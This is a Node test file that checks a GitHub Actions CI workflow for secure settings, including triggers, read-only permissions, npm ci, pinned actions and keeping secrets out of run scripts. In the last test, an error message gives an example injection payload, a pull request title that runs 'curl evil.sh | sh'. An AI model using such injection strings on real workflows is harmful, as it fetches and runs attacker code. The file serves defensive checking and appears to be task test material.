import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFile, same } from './_helpers.mjs';
import { parseYaml } from './_yaml.mjs';

const FILE = '.github/workflows/ci.yml';
let workflow;
function load() {
  if (workflow) return workflow;
  const text = readFile(FILE);
  assert.ok(text !== null, `There is no ${FILE}.`);
  try { workflow = parseYaml(text); } catch (error) { assert.fail(`${FILE} is not valid YAML (or uses YAML this check does not read): ${error.message}`); }
  assert.ok(workflow && typeof workflow === 'object' && !Array.isArray(workflow), `${FILE} should be a mapping with name, on, permissions and jobs.`);
  return workflow;
}
const jobs = () => {
  const all = load().jobs;
  assert.ok(all && typeof all === 'object' && Object.keys(all).length, 'The workflow has no jobs.');
  return Object.entries(all).map(([id, job]) => ({ id, ...(job ?? {}), steps: Array.isArray(job?.steps) ? job.steps : [] }));
};
const runs = (job) => job.steps.map((step) => (typeof step?.run === 'string' ? step.run : '')).join('\n');
const testJob = () => jobs().find((job) => /\bnpm\s+(test|run\s+test)\b/.test(runs(job)));

/** The trigger names in `on`, which may be a string, a list or a mapping. */
function triggers(on) {
  if (typeof on === 'string') return { [on]: null };
  if (Array.isArray(on)) return Object.fromEntries(on.map((name) => [name, null]));
  return on && typeof on === 'object' ? on : {};
}

test('the workflow runs on pushes to main and on every pull request', () => {
  const on = triggers(load().on);
  assert.ok('push' in on, 'Run the workflow on push.');
  assert.ok('pull_request' in on, 'Run the workflow on pull_request too, so a change is tested before it is merged, not after.');
  assert.ok(!('pull_request_target' in on), 'pull_request_target runs with write access and secrets on code from forks. Use pull_request.');
  const branches = on.push?.branches;
  if (branches !== undefined) assert.ok([].concat(branches).includes('main'), 'push.branches leaves out main.');
});

test('the workflow token is read-only by default', () => {
  const permissions = load().permissions;
  assert.ok(permissions && typeof permissions === 'object', 'Add a top-level permissions block with contents: read. Without it the GITHUB_TOKEN of every job may get write access to the repository.');
  assert.equal(permissions.contents, 'read', 'Set permissions: contents: read.');
  const writes = Object.entries(permissions).filter(([, level]) => level === 'write');
  same(writes, [], `A test workflow does not need write permissions (${writes.map(([scope]) => scope).join(', ')}).`);
});

test('a test job installs from the lockfile with npm ci and runs npm test, with a time limit', () => {
  const job = testJob();
  assert.ok(job, 'No job runs npm test.');
  assert.ok(job['runs-on'], `Job ${job.id} needs runs-on, for example ubuntu-latest.`);
  const script = runs(job);
  assert.match(script, /\bnpm\s+ci\b/, `Job ${job.id} should install with npm ci: it installs exactly the lockfile and fails if package.json and the lockfile disagree.`);
  assert.doesNotMatch(script, /\bnpm\s+(install|i)\b/, `Job ${job.id} also runs npm install, which can change what gets installed. Use npm ci only.`);
  assert.ok(script.search(/\bnpm\s+ci\b/) < script.search(/\bnpm\s+(test|run\s+test)\b/), 'Install (npm ci) before npm test.');
  assert.ok(Number.isInteger(job['timeout-minutes']) && job['timeout-minutes'] > 0 && job['timeout-minutes'] <= 30, `Give job ${job.id} a timeout-minutes of 30 or less. The default is 6 hours, so a hung test burns runner time all afternoon.`);
});

test('actions are pinned to a release, not to a moving branch', () => {
  const uses = jobs().flatMap((job) => job.steps.filter((step) => typeof step?.uses === 'string').map((step) => ({ job: job.id, uses: step.uses })));
  assert.ok(uses.some((item) => /^actions\/checkout@/.test(item.uses)), 'The test job needs actions/checkout to get the code.');
  for (const { job, uses: ref } of uses) {
    const version = ref.split('@')[1];
    assert.ok(version, `${ref} in job ${job} has no version. Write owner/action@v4 (or a full commit hash).`);
    assert.ok(/^(v\d+(\.\d+){0,2}|[0-9a-f]{40})$/.test(version), `${ref} in job ${job} follows a branch, so the code that runs can change under you. Pin a release tag such as @v4, or a full commit hash.`);
  }
});

test('setup-node uses Node 22 and caches npm downloads', () => {
  const job = testJob();
  assert.ok(job, 'No job runs npm test.');
  const setup = job.steps.find((step) => typeof step?.uses === 'string' && /^actions\/setup-node@/.test(step.uses));
  assert.ok(setup, `Job ${job.id} should use actions/setup-node to install Node.`);
  const version = String(setup.with?.['node-version'] ?? '');
  assert.match(version, /^(22|\$\{\{\s*matrix\.)/, `node-version is "${version}". Use 22, the version package.json and the Dockerfile name, so CI tests what you ship.`);
  if (/^\$\{\{/.test(version)) {
    const matrix = [].concat(job.strategy?.matrix?.[/matrix\.([\w-]+)/.exec(version)[1]] ?? []);
    assert.ok(matrix.map(String).includes('22'), 'The node-version matrix should include 22.');
  }
  const cached = setup.with?.cache === 'npm' || job.steps.some((step) => typeof step?.uses === 'string' && /^actions\/cache@/.test(step.uses));
  assert.ok(cached, 'Cache npm downloads between runs: add cache: npm under the setup-node step’s with (it keys the cache on package-lock.json).');
});

test('the image is built only after the tests pass', () => {
  const tests = testJob();
  assert.ok(tests, 'No job runs npm test.');
  const build = jobs().find((job) => /\bdocker\s+(build|buildx\s+build)\b/.test(runs(job)) || job.steps.some((step) => /^docker\/build-push-action@/.test(step?.uses ?? '')));
  assert.ok(build, 'Add a second job that builds the Docker image (docker build -t pinboard .).');
  assert.notEqual(build.id, tests.id, 'Build the image in its own job, so a broken Dockerfile and a failing test show up as different failures.');
  assert.ok([].concat(build.needs ?? []).includes(tests.id), `Job ${build.id} should have needs: ${tests.id}, so the image is only built from code whose tests pass.`);
});

test('secrets and untrusted input never appear inside run scripts', () => {
  const secretEnv = new Set();
  const collect = (env) => { for (const [name, value] of Object.entries(env ?? {})) if (/\$\{\{\s*secrets\./.test(String(value))) secretEnv.add(name); };
  collect(load().env);
  for (const job of jobs()) {
    collect(job.env);
    for (const step of job.steps) {
      collect(step?.env);
      const run = typeof step?.run === 'string' ? step.run : '';
      assert.doesNotMatch(run, /\$\{\{\s*secrets\./, `A run script in job ${job.id} contains \${{ secrets... }}. GitHub pastes the value into the script text before it runs, so it can end up in logs and in error messages. Pass it in through env: and use the variable.`);
      assert.doesNotMatch(run, /\$\{\{\s*github\.event\./, `A run script in job ${job.id} pastes \${{ github.event... }} into the shell. A pull request title like "a; curl evil.sh | sh" then runs as code. Pass it through env:.`);
      for (const name of secretEnv) {
        assert.doesNotMatch(run, new RegExp(`\\b(echo|printf)\\b[^\\n]*\\$\\{?${name}\\b`), `A run script in job ${job.id} prints ${name}, which holds a secret. Never echo secrets, even "to check they are set".`);
      }
    }
  }
});
